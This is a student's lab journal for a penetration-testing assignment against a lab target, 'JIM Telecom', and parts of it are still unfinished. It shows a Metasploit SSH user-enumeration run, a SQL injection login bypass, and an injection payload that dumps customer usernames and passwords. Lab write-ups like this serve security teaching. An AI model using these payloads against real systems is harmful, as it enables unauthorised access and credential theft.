# Assignment

Extra Credit Lab - JIM Telecom

JIM Telecom is requesting you test their systems - please complete the following deliverables.

## Deliverables
### Deliverable 1
Provide commands and screenshots showing your findings of the target network. Include the following:
- Target IP Address
- Open ports
- Discovered vulnerabilities

### Deliverable 2
Find a foothold into the target and enumerate the internal network. Include the following:
- IP addresses
- Open ports
- Services
- Vulnerabilities

### Deliverable 3
Look for sensitive data that the organization wants to protect. Document how you found it and provide a screenshot of some of the data.

### Deliverable 4
Provide details on how the organization could improve their security.



# Techjournal

## Deliverable 1
> Provide commands and screenshots showing your findings of the target network. Include the following:
> - Target IP Address
> - Open ports
> - Discovered vulnerabilities

Target IP is `10.0.17.200` with HTTP(S) and SSH ports open.

[screenshot]

OpenSSH has a vuln (CVE-2018-15473) and metasploit has a tool for it.

## Deliverable 2
> Find a foothold into the target and enumerate the internal network. Include the following:
> - IP addresses
> - Open ports
> - Services
> - Vulnerabilities

First, I run the metasploit script.
```
msfconsole
use auxiliary/scanner/ssh/ssh_enumusers
set RHOSTS 10.0.17.200
set USER_FILE /usr/share/metasploit-framework/data/wordlists/ # unix_users.txt or other user list I found
run
```
Example using `unix_users.txt`  
<img width="741" height="436" alt="msfconsole" src="https://github.com/user-attachments/assets/0ef2172b-6bcc-450e-8e5a-bd48884addb7" />

Since this only provides users, I move to the website. There are many submission fields on both the homepage and the contact page - this might be exploitable. First, we'll trying logging in:  
<img width="252" height="219" alt="image" src="https://github.com/user-attachments/assets/835501a8-9a8f-4f82-9afc-7930f9d1f8f8" />

This fails, but we know it's a php file. This means we can try some sql injection, assuming there is a database there.

We'll try on user `jdoe` with the following input:
```
jdoe' OR '1'='1
```
<img width="400" height="278" alt="image" src="https://github.com/user-attachments/assets/702210f7-85fb-4f6a-8c2b-7e4c41917ae6" />

Hey look, we're in.

<img width="1603" height="780" alt="image" src="https://github.com/user-attachments/assets/0768e587-5dc1-4380-8093-88bbff047d61" />

Let's see if any other pages are vulnerable and if we can dump the database. We'll run the following on the contact page.
```
test', (SELECT GROUP_CONCAT(username,':',password) FROM customers), 'test', 'test', 'test')--
```

<img width="761" height="569" alt="image" src="https://github.com/user-attachments/assets/1aa1297f-68db-42c2-b5c8-cfb089e6c4b9" />



## Deliverable 3
> Look for sensitive data that the organization wants to protect. Document how you found it and provide a screenshot of some of the data.



## Deliverable 4
> Provide details on how the organization could improve their security.
